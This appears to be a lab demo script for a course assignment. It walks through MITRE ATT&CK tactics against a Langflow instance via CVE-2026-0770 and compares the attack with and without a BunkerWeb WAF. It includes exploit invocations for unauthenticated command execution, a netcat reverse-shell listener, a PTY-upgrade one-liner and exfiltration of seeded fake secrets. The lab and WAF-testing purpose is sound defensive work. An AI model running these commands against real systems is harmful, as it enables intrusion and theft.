# Demo script — MITRE ATT&CK walkthrough

Commands to run live, one block per required tactic. Set the target once:

```bash
# two-VM demo: victim VM host-only IP; host dry run: 127.0.0.1
VICTIM=192.168.56.10
DIRECT=$VICTIM:7860        # no WAF
WAF=$VICTIM:8080           # through BunkerWeb
```
Run everything from the `attacker/` directory (`cd attacker`).

---

## 1. Reconnaissance
*Identify the target and the vulnerable endpoint — without exploiting it.*
```bash
python3 exploit.py $DIRECT --mode recon
```
Show: product = Langflow, the reported **version**, and that
`/api/v1/validate/code` responds. (Equivalent manual check:
`curl -s http://$DIRECT/api/v1/version`.)

## 2. Resource Development
*Prepare the tooling and the payloads.*
```bash
less UPSTREAM.md        # the public PoC we based this on + what we changed
sed -n '1,40p' exploit.py   # our recon/exec/shell/exfil payloads & lab guard
nc -lvnp 4444 &         # stand up the reverse-shell handler (allowed tooling)
```
Talk through: the `validate/code` payloads (decorator / default-argument
execution) and the Python reverse shell (the image has no bash).

## 3. Initial Access + 4. Execution
*Gain and use code execution through CVE-2026-0770.* (One endpoint gives both.)
```bash
# unauthenticated command execution — resolves "does it work with no auth?"
python3 exploit.py $DIRECT --mode exec --auth none --cmd id
# then an interactive reverse shell (listener from step 2):
python3 exploit.py $DIRECT --mode shell --lhost $VICTIM_ATTACKER_IP --lport 4444
```
Show: `id` returns `uid=1000(user) gid=0(root)` (RCE in the container; the tool
first grabs a free token via `/api/v1/auto_login`, so no credentials are needed),
then the caught shell. Upgrade: `python3 -c 'import pty;pty.spawn("/bin/sh")'`.

## 5. Exfiltration
*Steal the seeded FAKE test data (no real personal data).*
```bash
python3 exploit.py $DIRECT --mode exfil --out loot
cat loot/fake_secrets.env     # dummy API keys / password, all TEST-FAKE
```

---

## WAF comparison (assignment requirement)
Same exploit, three outcomes:
```bash
# A. direct, no WAF  -> succeeds
python3 exploit.py $DIRECT --mode exec --cmd id
# B. BunkerWeb, default rules -> record blocked/allowed
python3 exploit.py $WAF --mode exec --cmd id
# C. BunkerWeb, custom rule -> blocked (HTTP 403)
#    (on victim: set CUSTOM_MODSEC_RULE in .env, docker compose up -d)
python3 exploit.py $WAF --mode exec --cmd id
# D. benign UI still works through the WAF with the custom rule on:
curl -s -o /dev/null -w '%{http_code}\n' http://$WAF/
```
Show the BunkerWeb log line for the block:
```bash
# on the victim VM
docker logs lab-bunkerweb 2>&1 | grep -i "100770\|validate/code\|ModSecurity"
```

## One-shot (optional)
```bash
python3 exploit.py $DIRECT --mode full --cmd id --out loot   # recon+exec+exfil
```
